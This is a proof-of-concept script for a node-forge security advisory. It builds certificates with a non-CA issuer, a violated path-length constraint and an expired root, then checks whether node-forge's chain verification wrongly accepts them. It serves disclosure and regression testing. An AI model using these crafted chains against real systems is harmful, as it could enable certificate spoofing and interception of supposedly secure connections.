// Security Advisory PoC
//
// https://github.com/digitalbazaar/forge/security/advisories/GHSA-j9p8-jr9h-jf4f
//
// @iamatownboy
//
// Regression tests: tests/unit/x509.js ("issuer from the CA store").
// Case 3 (an expired root in the CA store) is still accepted in 1.5.0.
//
// Run: node tests/pocs/ghsa-j9p8-jr9h-jf4f.js

// PoC (node-forge verifyCertificateChain). Run from the root of a node-forge checkout:
//   node poc.js
// In each case the CA store holds one certificate. "omitted" = the peer does not send it,
// "included" = the peer sends it as the last certificate of the chain. Every certificate has its own key.
const forge = require('../../lib/index');
const pki = forge.pki;

let serial = 1;
const newKey = () => pki.rsa.generateKeyPair(1024);
function issue(cn, issuerCn, subjectKey, issuerKey, extensions, notBefore, notAfter) {
  const c = pki.createCertificate();
  c.publicKey = subjectKey.publicKey;
  c.serialNumber = '0' + serial++;
  c.validity.notBefore = notBefore || new Date(Date.now() - 86400000);
  c.validity.notAfter = notAfter || new Date(Date.now() + 86400000);
  c.setSubject([{name: 'commonName', value: cn}]);
  c.setIssuer([{name: 'commonName', value: issuerCn}]);
  c.setExtensions(extensions);
  c.sign(issuerKey.privateKey, forge.md.sha256.create());
  return pki.certificateFromPem(pki.certificateToPem(c));
}
function verify(store, chain) {
  try { pki.verifyCertificateChain(pki.createCaStore(store), chain); return 'ACCEPTED'; }
  catch(e) { return 'rejected: ' + e.message; }
}
const caExt = [{name: 'basicConstraints', cA: true}, {name: 'keyUsage', keyCertSign: true}];

// 1. CA store holds a non-CA certificate (basicConstraints cA=false)
const kNonCa = newKey(), kLeaf1 = newKey();
const nonCa = issue('intermediate', 'root', kNonCa, newKey(), [{name: 'basicConstraints', cA: false}]);
const leaf1 = issue('leaf', 'intermediate', kLeaf1, kNonCa, []);
// 2. CA store holds a root with pathLenConstraint=0; chain = [leaf, subCA]
const kRoot = newKey(), kSub = newKey(), kLeaf2 = newKey();
const root0 = issue('root', 'root', kRoot, kRoot,
  [{name: 'basicConstraints', cA: true, pathLenConstraint: 0}, {name: 'keyUsage', keyCertSign: true}]);
const subCa = issue('subCA', 'root', kSub, kRoot, caExt);
const leaf2 = issue('leaf', 'subCA', kLeaf2, kSub, []);
// 3. CA store holds an expired root
const kOld = newKey(), kLeaf3 = newKey();
const expired = issue('expiredRoot', 'expiredRoot', kOld, kOld, caExt,
  new Date(Date.now() - 200000), new Date(Date.now() - 100000));
const leaf3 = issue('leaf', 'expiredRoot', kLeaf3, kOld, []);

console.log('1 non-CA store cert  omitted :', verify([nonCa], [leaf1]));
console.log('1 non-CA store cert  included:', verify([nonCa], [leaf1, nonCa]));
console.log('2 pathLen=0 root     omitted :', verify([root0], [leaf2, subCa]));
console.log('2 pathLen=0 root     included:', verify([root0], [leaf2, subCa, root0]));
console.log('3 expired root       omitted :', verify([expired], [leaf3]));
console.log('3 expired root       included:', verify([expired], [leaf3, expired]));
